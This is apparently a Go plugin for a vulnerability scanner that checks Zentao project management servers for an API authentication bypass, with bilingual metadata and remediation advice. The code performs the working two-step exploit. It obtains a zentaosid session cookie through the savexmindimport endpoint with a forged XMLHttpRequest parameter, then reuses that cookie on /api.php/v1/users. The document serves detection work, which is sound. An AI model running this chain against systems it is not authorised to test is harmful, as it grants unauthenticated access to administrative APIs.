//go:build ignore

// @meta:Name=禅道项目管理系统 API 认证绕过
// @meta:Level=high
// @meta:Description=禅道项目管理系统的 /api.php 接口在携带 HTTP_X_REQUESTED_WITH=XMLHttpRequest 请求头调用 savexmindimport 功能时，会为未认证会话签发合法的 zentaosid 会话 Cookie，形成认证绕过链。
// @meta:Description+=本 POC 先请求该接口提取 Set-Cookie 中的 zentaosid，再携带该会话访问 /api.php/v1/users 后台接口；判定依据为响应中出现 "no company-browse priv" 权限校验特征（说明已进入登录态上下文而非匿名拒绝页）。
// @meta:Solution=升级禅道到官方修复版本；对 /api.php 入口严格校验会话状态，禁止未认证请求通过伪造 HTTP_X_REQUESTED_WITH 进入内部功能分支签发会话。
// @meta:Lang=php
// @meta:Tags=auth-bypass
// @meta:Confidence=85
// @meta:TestDepth=single-domain
// @meta:DefaultLanguage=cn
// @meta:Name.en=Zentao Project Management API Authentication Bypass
// @meta:Description.en=The /api.php endpoint of Zentao issues a valid zentaosid session cookie to unauthenticated sessions when savexmindimport is called with HTTP_X_REQUESTED_WITH=XMLHttpRequest. This POC extracts the cookie and uses it to reach /api.php/v1/users; detection is based on the "no company-browse priv" authorization context marker.
// @meta:Solution.en=Upgrade Zentao to the patched version; enforce strict session validation on /api.php and never issue sessions to unauthenticated requests.

package main

import (
	"scan"
)

// baseURL 从 Flow.URL 提取 scheme://host[:port]
func baseURL(raw string) string {
	scheme := scan.URLScheme(raw)
	hp := scan.RegexExtract(raw, "^[a-zA-Z][a-zA-Z0-9+.-]*://([^/?#]+)")
	if hp == "" {
		return ""
	}
	return scheme + "://" + hp
}

func main() {
	base := baseURL(scan.Flow.URL)
	if base == "" {
		return
	}

	// 步骤1：调用 savexmindimport 功能触发未认证会话签发
	resp := scan.HTTP("GET", base+"/api.php?m=testcase&f=savexmindimport&HTTP_X_REQUESTED_WITH=XMLHttpRequest&productID=hxsjoqkyiveutbzwlvjv&branch=rbpcotcxawqpqhvhqfpp", nil, "")
	if resp.Error != "" || resp.StatusCode == 0 {
		return
	}

	// 提取 zentaosid 会话标识（优先响应 Cookie 列表，其次响应头）
	sid := scan.RegexExtract(scan.Join(resp.Cookies, "\n"), `zentaosid=([^;]+)`)
	if sid == "" {
		sid = scan.RegexExtract(resp.Headers["set-cookie"], `zentaosid=([^;]+)`)
	}
	if sid == "" {
		return
	}

	// 步骤2：携带提取到的会话访问后台用户接口
	resp2 := scan.HTTP("GET", base+"/api.php/v1/users", map[string]string{"Cookie": "zentaosid=" + sid}, "")
	if resp2.Error != "" || resp2.StatusCode == 0 {
		return
	}

	if scan.Contains(resp2.Body, "no company-browse priv") {
		scan.Report(scan.VulnFinding{
			Name:     "禅道项目管理系统 API 认证绕过",
			Detail:   "利用 savexmindimport 接口为未认证会话签发的 zentaosid 成功访问后台 /api.php/v1/users 接口，绕过登录认证",
			Evidence: "zentaosid=" + scan.Substr(sid, 0, 8) + "*** 访问 /api.php/v1/users 返回权限校验特征：no company-browse priv",
			Level:    "high",
			URL:      resp2.URL,
		})
	}
}
